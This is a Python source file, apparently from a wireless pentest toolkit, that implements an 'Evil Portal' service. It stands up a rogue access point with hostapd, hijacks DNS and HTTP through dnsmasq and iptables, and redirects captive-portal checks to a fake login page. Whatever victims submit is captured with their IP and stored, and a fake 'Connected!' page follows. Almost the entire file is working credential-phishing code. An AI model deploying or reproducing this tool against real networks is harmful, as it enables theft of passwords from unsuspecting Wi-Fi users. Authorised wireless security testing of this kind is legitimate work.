"""Process-wide singleton for the Evil Portal background service."""
from __future__ import annotations

import http.server
import json
import threading
import urllib.parse
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

from flint.core.background_service import BackgroundServiceRuntime
from flint.core.service_registry import flint_background_service


_SUCCESS_PAGE = (
    "<!DOCTYPE html><html><head><meta charset='UTF-8'><title>Connected</title>"
    "<style>body{font-family:sans-serif;background:#fff;display:flex;"
    "justify-content:center;align-items:center;height:100vh;margin:0;text-align:center}"
    "</style></head><body><div>"
    "<h2 style='color:#1a73e8'>&#10003; Connected!</h2>"
    "<p>You are now connected to the internet.</p>"
    "</div></body></html>"
)


class _PortalHTTPHandler(http.server.BaseHTTPRequestHandler):
    portal_html: str = ""
    capture_cb: Any = None

    def log_message(self, fmt: str, *args: object) -> None:
        pass

    def _send_html(self, body: str, code: int = 200) -> None:
        encoded = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(encoded)))
        self.end_headers()
        self.wfile.write(encoded)

    def do_GET(self) -> None:  # noqa: N802
        captive_paths = {
            "/generate_204", "/gen_204", "/hotspot-detect.html",
            "/ncsi.txt", "/connecttest.txt", "/redirect",
            "/success.txt", "/canonical.html", "/fwlink",
        }
        if self.path in captive_paths or self.path.startswith("/generate_204"):
            self.send_response(302)
            self.send_header("Location", "http://192.168.4.1/")
            self.end_headers()
            return
        self._send_html(self.__class__.portal_html)

    def do_POST(self) -> None:  # noqa: N802
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode(errors="replace")
        fields = dict(urllib.parse.parse_qsl(body))
        cb = self.__class__.capture_cb
        if cb is not None:
            cb(self.client_address[0], fields)
        self._send_html(_SUCCESS_PAGE)


@flint_background_service
class EvilPortalRuntime(BackgroundServiceRuntime):
    _ICON = chr(0xF1EB)  # fa-wifi

    def __init__(self) -> None:
        super().__init__()
        self._running = False
        self._ssid = ""
        self._iface = ""
        self._template_key = ""
        self._template_html = ""
        self._allow_internet = False
        self._credentials: list[dict] = []
        self._error: str | None = None
        self._http_server: http.server.HTTPServer | None = None
        self._lock = threading.Lock()

    @property
    def running(self) -> bool:
        return self._running

    @property
    def ssid(self) -> str:
        return self._ssid

    @property
    def iface(self) -> str:
        return self._iface

    @property
    def template(self) -> str:
        return self._template_key

    @property
    def allow_internet(self) -> bool:
        return self._allow_internet

    @property
    def error(self) -> str | None:
        return self._error

    @property
    def credentials(self) -> list[dict]:
        with self._lock:
            return list(self._credentials)

    def add_credential(self, ip: str, fields: dict, ctx: Any) -> None:
        entry = {
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "ip": ip,
            "fields": fields,
        }
        with self._lock:
            self._credentials.append(entry)
            key = f"cred_{len(self._credentials)}"
        if ctx is not None:
            ctx.hal.storage_set(ctx, "evil_portal", key, json.dumps(entry))

    def stop(self, ctx: Any) -> None:
        self._running = False
        if self._http_server is not None:
            try:
                self._http_server.server_close()
            except Exception:
                pass
            self._http_server = None
        if ctx is None:
            self._remove_icon()
            return
        hal = ctx.hal
        self._kill_by_pidfile("/tmp/flint_portal/hostapd.pid", ctx)
        self._kill_by_pidfile("/tmp/flint_portal/dnsmasq.pid", ctx)
        hal.sys_exec(["iptables", "-t", "nat", "-F"])
        hal.sys_exec(["ip", "addr", "flush", "dev", self._iface])
        if self._allow_internet:
            hal.sys_exec(["sysctl", "-w", "net.ipv4.ip_forward=0"])
        for service in ("NetworkManager", "networking", "dhcpcd"):
            code, _ = hal.sys_exec(["systemctl", "restart", service])
            if code == 0:
                break
        self._remove_icon()

    def _kill_by_pidfile(self, pidfile: str, ctx: Any) -> None:
        try:
            pid = Path(pidfile).read_text().strip()
            if pid.isdigit():
                ctx.hal.sys_exec(["kill", pid])
            Path(pidfile).unlink(missing_ok=True)
        except (FileNotFoundError, OSError):
            pass

    def start(
        self,
        ssid: str,
        iface: str,
        template_key: str,
        template_html: str,
        allow_internet: bool,
        ctx: Any,
    ) -> None:
        if self._running:
            return
        self._ssid = ssid
        self._iface = iface
        self._template_key = template_key
        self._template_html = template_html
        self._allow_internet = allow_internet
        self._error = None
        self._credentials = []
        self._running = True
        self._add_icon()
        threading.Thread(target=self._start_portal, args=(ctx,), daemon=True).start()

    def _start_portal(self, ctx: Any) -> None:
        try:
            self._setup_network(ctx)
            self._run_http_server(ctx)
        except Exception as exc:
            self._error = str(exc)
        finally:
            self._running = False
            self._remove_icon()
            if ctx is not None:
                ctx.hal.sys_exec(["iptables", "-t", "nat", "-F"])

    def _checked_exec(self, argv: list[str], ctx: Any) -> str:
        code, out = ctx.hal.sys_exec(argv)
        if code != 0:
            raise RuntimeError(f"{argv[0]} failed (exit {code}): {out[:80]}")
        return out

    def _setup_network(self, ctx: Any) -> None:
        hal = ctx.hal
        hostapd_conf = (
            f"interface={self._iface}\n"
            "driver=nl80211\n"
            f"ssid={self._ssid}\n"
            "hw_mode=g\nchannel=6\nmacaddr_acl=0\nauth_algs=1\nignore_broadcast_ssid=0\n"
        )
        hal.sys_exec(["mkdir", "-p", "/tmp/flint_portal"])
        self._write_config("/tmp/flint_portal/hostapd.conf", hostapd_conf)

        dnsmasq_conf = (
            f"interface={self._iface}\n"
            "bind-interfaces\n"
            "dhcp-range=192.168.4.2,192.168.4.20,255.255.255.0,24h\n"
            "dhcp-option=3,192.168.4.1\ndhcp-option=6,192.168.4.1\n"
            "address=/#/192.168.4.1\n"
            "no-resolv\nno-poll\n"
        )
        self._write_config("/tmp/flint_portal/dnsmasq.conf", dnsmasq_conf)

        self._checked_exec(["ip", "link", "set", self._iface, "up"], ctx)
        self._checked_exec(["ip", "addr", "flush", "dev", self._iface], ctx)
        self._checked_exec(["ip", "addr", "add", "192.168.4.1/24", "dev", self._iface], ctx)

        code, out = hal.sys_exec([
            "hostapd", "-B", "-P", "/tmp/flint_portal/hostapd.pid",
            "/tmp/flint_portal/hostapd.conf",
        ])
        if code != 0:
            raise RuntimeError(f"hostapd failed: {out[:80]}")

        code, out = hal.sys_exec([
            "dnsmasq", "--conf-file=/tmp/flint_portal/dnsmasq.conf",
            "--pid-file=/tmp/flint_portal/dnsmasq.pid",
        ])
        if code != 0:
            raise RuntimeError(f"dnsmasq failed: {out[:80]}")

        self._checked_exec(["iptables", "-t", "nat", "-F"], ctx)
        self._checked_exec([
            "iptables", "-t", "nat", "-A", "PREROUTING",
            "-i", self._iface, "-p", "tcp", "--dport", "80",
            "-j", "DNAT", "--to-destination", "192.168.4.1:80",
        ], ctx)
        self._checked_exec([
            "iptables", "-t", "nat", "-A", "PREROUTING",
            "-i", self._iface, "-p", "udp", "--dport", "53",
            "-j", "DNAT", "--to-destination", "192.168.4.1:53",
        ], ctx)
        if self._allow_internet:
            self._checked_exec(["sysctl", "-w", "net.ipv4.ip_forward=1"], ctx)
            self._checked_exec(
                ["iptables", "-t", "nat", "-A", "POSTROUTING", "-j", "MASQUERADE"], ctx
            )

    def _write_config(self, path: str, content: str) -> None:
        with open(path, "w") as fh:
            fh.write(content)

    def _run_http_server(self, ctx: Any) -> None:
        capture_cb = lambda ip, fields: self.add_credential(ip, fields, ctx)  # noqa: E731
        portal_html = self._template_html

        class _Handler(_PortalHTTPHandler):
            pass

        _Handler.portal_html = portal_html
        _Handler.capture_cb = capture_cb

        try:
            self._http_server = http.server.HTTPServer(("0.0.0.0", 80), _Handler)
        except (PermissionError, OSError) as exc:
            raise RuntimeError(f"Cannot bind port 80: {exc}. Run flint as root.") from exc

        self._http_server.timeout = 0.5
        while self._running:
            self._http_server.handle_request()

    def should_autostart(self, ctx: Any) -> bool:
        return False

    def autostart(self, ctx: Any) -> None:
        pass


EVIL_PORTAL_RUNTIME = EvilPortalRuntime()
